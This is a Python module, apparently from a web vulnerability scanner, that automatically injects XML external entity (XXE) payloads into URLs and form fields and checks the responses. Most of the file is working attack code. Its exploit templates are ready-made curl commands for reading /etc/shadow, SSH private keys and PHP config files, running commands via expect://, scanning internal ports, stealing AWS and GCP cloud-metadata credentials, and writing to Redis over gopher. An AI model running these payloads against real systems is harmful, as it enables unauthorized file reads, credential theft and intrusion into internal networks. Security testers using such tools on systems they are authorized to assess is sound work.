import re
from urllib.parse import urlencode
from .base import BaseScanner
from ..models import Vulnerability, Severity, VulnType, Form
from ..payloads import (XXE_BASIC, XXE_PARAMETER, XXE_PHP, XXE_SSRF, XXE_XINCLUDE, 
                        XXE_SVG, XXE_FILES, XXE_ERRORS, FILE_SIGNATURES)

class XXEScanner(BaseScanner):
    def scan(self, urls: list[str], forms: list[Form]) -> list[Vulnerability]:
        vulns = []
        for form in forms:
            vulns.extend(self._form(form))
        for url in urls:
            vulns.extend(self._url(url))
        return vulns

    def _url(self, url: str) -> list[Vulnerability]:
        vulns = []
        
        indicators = ['api', 'xml', 'soap', 'service', 'feed', 'rss', 'upload', 
                     'import', 'export', 'parse', 'data', 'rest', 'wsdl', 'config']
        if not any(i in url.lower() for i in indicators):
            return vulns

        self.log(f"XXE → {url[:60]}...")

        all_payloads = XXE_BASIC + XXE_PARAMETER
        if self.config.aggressive:
            all_payloads += XXE_PHP + XXE_XINCLUDE + XXE_SVG

        for template in all_payloads:
            for target in XXE_FILES[:8]:
                payload = template.format(file=target)
                
                for ct in ['application/xml', 'text/xml', 'application/soap+xml']:
                    r = self.post(url, payload, ct)
                    if r:
                        v = self._check_file(r.text, url, payload, target)
                        if v:
                            vulns.append(v)
                            self.log("XXE File Read!", "vuln")
                            return vulns

        if self.config.aggressive:
            for payload in XXE_SSRF:
                for ct in ['application/xml', 'text/xml']:
                    r = self.post(url, payload, ct)
                    if r and self._ssrf_indicator(r.text):
                        vulns.append(Vulnerability(
                            vuln_type=VulnType.XXE_SSRF,
                            severity=Severity.HIGH,
                            url=url,
                            param=None,
                            payload=payload[:200],
                            evidence="SSRF response indicators detected",
                            description="XXE with SSRF capability",
                            impact="Internal network scanning. Access to cloud metadata. Potential RCE via internal services.",
                            remediation="Disable DTD processing. Block outbound connections.",
                            exploit=self._exploit_ssrf(url),
                            cvss=8.6,
                            confidence=0.7,
                        ))
                        self.log("XXE SSRF!", "vuln")
                        return vulns

        return vulns

    def _form(self, form: Form) -> list[Vulnerability]:
        vulns = []
        
        xml_fields = ['xml', 'data', 'content', 'body', 'payload', 'input', 'file', 'import', 'config']
        
        target = None
        for f in form.fields:
            if f.name and any(x in f.name.lower() for x in xml_fields):
                target = f
                break
        
        if not target:
            for f in form.fields:
                if f.field_type in ('text', 'textarea', 'hidden'):
                    target = f
                    break
        
        if not target:
            return vulns

        self.log(f"XXE Form → {form.action[:50]}...")

        base = {f.name: f.value or 'test' for f in form.fields if f.name}

        all_payloads = XXE_BASIC + XXE_PARAMETER
        if self.config.aggressive:
            all_payloads += XXE_PHP

        for template in all_payloads:
            for file in XXE_FILES[:5]:
                payload = template.format(file=file)
                data = base.copy()
                data[target.name] = payload

                r = self.post(form.action, data) if form.method == 'POST' else self.get(f"{form.action}?{urlencode(data)}")

                if r:
                    v = self._check_file(r.text, form.action, payload, file, target.name)
                    if v:
                        vulns.append(v)
                        self.log(f"XXE Form: {target.name}", "vuln")
                        return vulns

        return vulns

    def _check_file(self, text: str, url: str, payload: str, file: str, param: str = None) -> Vulnerability | None:
        for key, patterns in FILE_SIGNATURES.items():
            if key in file or file in key:
                for p in patterns:
                    m = re.search(p, text, re.MULTILINE | re.IGNORECASE)
                    if m:
                        s, e = max(0, m.start()-40), min(len(text), m.end()+100)
                        return Vulnerability(
                            vuln_type=VulnType.XXE_FILE,
                            severity=Severity.CRITICAL,
                            url=url,
                            param=param,
                            payload=payload[:300],
                            evidence=f"File content:\n{text[s:e]}",
                            description=f"XXE - Read {file}",
                            impact="Arbitrary file read. Source code disclosure. Credential theft. Path to RCE.",
                            remediation="Disable DTD. Disable external entities. Use defusedxml/JAXP/libxml_disable_entity_loader.",
                            exploit=self._exploit_file(url, file),
                            cvss=9.1,
                            confidence=0.98,
                        )

        if 'php://filter' in payload:
            b64 = re.search(r'[A-Za-z0-9+/]{50,}={0,2}', text)
            if b64:
                return Vulnerability(
                    vuln_type=VulnType.XXE_FILE,
                    severity=Severity.CRITICAL,
                    url=url,
                    param=param,
                    payload=payload[:300],
                    evidence=f"Base64:\n{b64.group()[:200]}...",
                    description="XXE via PHP filter",
                    impact="File read via base64. Source code exfiltration.",
                    remediation="Disable DTD processing.",
                    exploit=self._exploit_php(url),
                    cvss=9.1,
                    confidence=0.95,
                )

        for p in XXE_ERRORS:
            if re.search(p, text, re.IGNORECASE):
                if any(x in text.lower() for x in ['entity', 'doctype', 'external', 'dtd']):
                    return Vulnerability(
                        vuln_type=VulnType.XXE,
                        severity=Severity.MEDIUM,
                        url=url,
                        param=param,
                        payload=payload[:300],
                        evidence="XML parser processes DTD/entities",
                        description="Potential XXE - Parser accepts external entities",
                        impact="May allow file read or SSRF with different payload.",
                        remediation="Disable DTD processing.",
                        exploit=self._exploit_file(url, '/etc/passwd'),
                        cvss=5.3,
                        confidence=0.5,
                    )

        return None

    def _ssrf_indicator(self, text: str) -> bool:
        indicators = [r'Connection refused', r'Connection timed out', r'<!DOCTYPE html',
                     r'<html', r'meta-data', r'ami-id', r'instance-id', r'security-credentials']
        return any(re.search(i, text, re.IGNORECASE) for i in indicators)

    def _exploit_file(self, url: str, file: str) -> str:
        return f"""# READ /etc/passwd
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'

# READ /etc/shadow (requires root)
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><foo>&xxe;</foo>'

# READ SOURCE CODE
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///var/www/html/config.php">]><foo>&xxe;</foo>'

# READ .SSH KEYS
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///root/.ssh/id_rsa">]><foo>&xxe;</foo>'

# WINDOWS
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>'
"""

    def _exploit_php(self, url: str) -> str:
        return f"""# READ PHP FILES AS BASE64
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=config.php">]><foo>&xxe;</foo>'

# DECODE THE BASE64
echo "BASE64_OUTPUT" | base64 -d

# RCE VIA EXPECT (if enabled)
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]><foo>&xxe;</foo>'
"""

    def _exploit_ssrf(self, url: str) -> str:
        return f"""# INTERNAL PORT SCAN
for port in 22 80 443 3306 5432 6379 8080 27017; do
  curl -X POST "{url}" \\
    -H "Content-Type: application/xml" \\
    -d "<?xml version=\\"1.0\\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \\"http://127.0.0.1:$port/\\">]><foo>&xxe;</foo>"
done

# AWS METADATA (get credentials)
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]><foo>&xxe;</foo>'

# GCP METADATA
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token">]><foo>&xxe;</foo>'

# INTERNAL ADMIN PANEL
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://localhost:8080/admin">]><foo>&xxe;</foo>'

# GOPHER SSRF (Redis exploit)
curl -X POST "{url}" \\
  -H "Content-Type: application/xml" \\
  -d '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_SET%20pwned%20true">]><foo>&xxe;</foo>'
"""
